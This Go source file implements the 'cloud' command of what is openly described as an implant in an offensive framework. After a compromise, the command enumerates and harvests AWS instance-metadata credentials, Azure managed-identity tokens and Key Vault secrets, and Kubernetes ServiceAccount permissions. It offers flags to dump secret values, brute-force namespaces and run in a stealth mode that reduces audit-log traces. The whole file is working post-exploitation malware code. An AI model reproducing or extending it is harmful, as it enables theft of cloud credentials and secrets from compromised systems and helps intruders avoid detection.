//go:build !nocap_cloud

package command

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"

	"internal/sync-mesh/pkg/cloud"
	"internal/sync-mesh/pkg/k8srecon"
)

// CloudCommand harvests the ambient cloud identity and secrets reachable from
// the workload the rascal landed in — AWS (IMDS role creds → STS/Secrets
// Manager), Azure (managed-identity token → Key Vault), Kubernetes (in-cluster
// ServiceAccount → API enumeration). Go-native HTTP only: no kubectl/aws-cli/az
// on the target. Blueprint Sprint 6.3.
type CloudCommand struct{}

func NewCloudCommand() *CloudCommand { return &CloudCommand{} }

func (c *CloudCommand) Name() string { return "cloud" }
func (c *CloudCommand) Description() string {
	return "cloud post-exploitation: AWS/Azure/K8s identity + secret enumeration (no cloud CLIs on target); " +
		"k8s --deep maps the full Kubernetes attack surface for the console's path engine"
}

// Execute accepts optional flags:
//
//	cloud                        → auto-detect platform(s), read-only enumeration
//	cloud aws                    → force AWS (probe IMDS even without env markers)
//	cloud azure --keyvault <url> → Azure managed identity + enumerate a Key Vault
//	cloud k8s                    → in-cluster ServiceAccount enumeration
//	cloud --dump-secrets          → also pull secret VALUES (LOUD — cloud audit trail)
//	cloud --region <r>            → AWS region override
//	cloud json                   → machine-readable JSON report
//
// And the deep Kubernetes path, which is a different tool rather than a louder
// flag on the same one:
//
//	cloud k8s --deep              → full attack-surface enumeration (pkg/k8srecon):
//	                                SSRR per namespace, a 40-check access-review
//	                                matrix, RBAC objects, workloads, nodes,
//	                                webhooks, CRDs and cloud-identity bridges
//	cloud k8s --deep --recon      → identity + permissions only, no object listing
//	cloud k8s --deep --reviewer   → whole-cluster audit (needs a read-only SA)
//	cloud k8s --deep --brute-ns   → find namespaces this identity cannot list
//	cloud k8s --deep --stealth    → skip SSRR/SSAR entirely (quietest, least useful)
//
// WHY --deep IS OPT-IN. The plain `cloud k8s` path is a handful of requests. The
// deep one sends hundreds — one audit-log entry per access review — and that is
// a decision an operator makes knowingly, not a default. The report says how
// many were sent.
//
// The deep report is the INPUT to the operator console's attack-path engine
// (pkg/k8sgraph): graph building, the weighted path search and the 46 inference
// rules all run there, so this implant does not carry them.
func (c *CloudCommand) Execute(ctx context.Context, args string) (string, error) {
	var (
		opts   cloud.Options
		asJSON bool
		toks   = strings.Fields(args)

		deep     bool
		deepOpts = k8srecon.Options{Mode: k8srecon.ModeOffensive, AllNamespaces: true}
	)

	needVal := func(i int, flag string) (string, error) {
		if i+1 >= len(toks) {
			return "", fmt.Errorf("%s requires a value", flag)
		}
		return toks[i+1], nil
	}

	for i := 0; i < len(toks); i++ {
		t := toks[i]
		switch {
		case flagIs(t, "aws"):
			opts.AWS = true
		case flagIs(t, "azure"):
			opts.Azure = true
		case flagIs(t, "k8s"), flagIs(t, "kubernetes"):
			opts.K8s = true
		case t == "--keyvault":
			val, e := needVal(i, t)
			if e != nil {
				return "", e
			}
			opts.KeyVaultURL = val
			opts.Azure = true // a vault URL implies the Azure path
			i++
		case t == "--region":
			val, e := needVal(i, t)
			if e != nil {
				return "", e
			}
			opts.Region = val
			i++
		case t == "--deep", flagIs(t, "deep"):
			deep = true
			opts.K8s = true
		case t == "--recon", flagIs(t, "recon"):
			deepOpts.Mode = k8srecon.ModeRecon
			deep, opts.K8s = true, true
		case t == "--reviewer", flagIs(t, "reviewer"):
			deepOpts.Mode = k8srecon.ModeReviewer
			deep, opts.K8s = true, true
		case t == "--brute-ns", flagIs(t, "brute-ns"), t == "--bruteforce-ns":
			deepOpts.BruteforceNamespaces = true
			deep, opts.K8s = true, true
		case t == "--stealth", flagIs(t, "stealth"):
			deepOpts.Stealth = true
			deep, opts.K8s = true, true
		case t == "--skip-ssar", flagIs(t, "skip-ssar"):
			deepOpts.SkipSSAR = true
			deep, opts.K8s = true, true
		case t == "--namespace", t == "--ns":
			val, e := needVal(i, t)
			if e != nil {
				return "", e
			}
			deepOpts.Namespaces = append(deepOpts.Namespaces, strings.Split(val, ",")...)
			deep, opts.K8s = true, true
			i++
		case t == "--dump-secrets", flagIs(t, "dump-secrets"):
			opts.DumpSecrets = true
			deepOpts.DumpSecrets = true
		// BOTH FORMS, like every other flag in this switch. This case accepted
		// only the bare word, so `cloud k8s --deep --json` answered "unknown
		// cloud argument" — the exact line the console's Kubernetes card, the
		// wiki and k8sapi.go's own error message all tell the operator to type.
		// The documented way into the attack-path engine did not work.
		case t == "--json", flagIs(t, "json"):
			asJSON = true
		default:
			return "", fmt.Errorf("unknown cloud argument %q", t)
		}
	}

	if deep {
		if !k8srecon.InCluster(deepOpts.SADir) {
			// A local filesystem check, no packets: saying so is more useful
			// than a connection error from an API server that is not there.
			return "", fmt.Errorf("cloud k8s --deep: not running inside a Kubernetes pod " +
				"(no ServiceAccount token at /var/run/secrets/kubernetes.io/serviceaccount). " +
				"The deep path needs the pod's own identity")
		}
		deepOpts.DumpSecrets = opts.DumpSecrets
		krep, kerr := k8srecon.Run(ctx, deepOpts)
		if kerr != nil && krep == nil {
			return "", fmt.Errorf("k8s enumeration failed: %w", kerr)
		}
		if asJSON {
			data, _ := json.Marshal(krep)
			return string(data), nil
		}
		out := krep.Summary()
		if kerr != nil {
			out += "\nnote            the run ended early: " + kerr.Error() +
				"\n                what had been collected is above.\n"
		}
		return out, nil
	}

	rep, err := cloud.Enumerate(ctx, opts)
	if err != nil && rep == nil {
		return "", fmt.Errorf("cloud enumeration failed: %w", err)
	}
	// A soft error (e.g. one platform unreachable) still yields a partial report;
	// Enumerate records it in rep.Errors, which String()/JSON surface honestly.

	if asJSON {
		data, _ := json.Marshal(rep)
		return string(data), nil
	}
	return rep.String(), nil
}
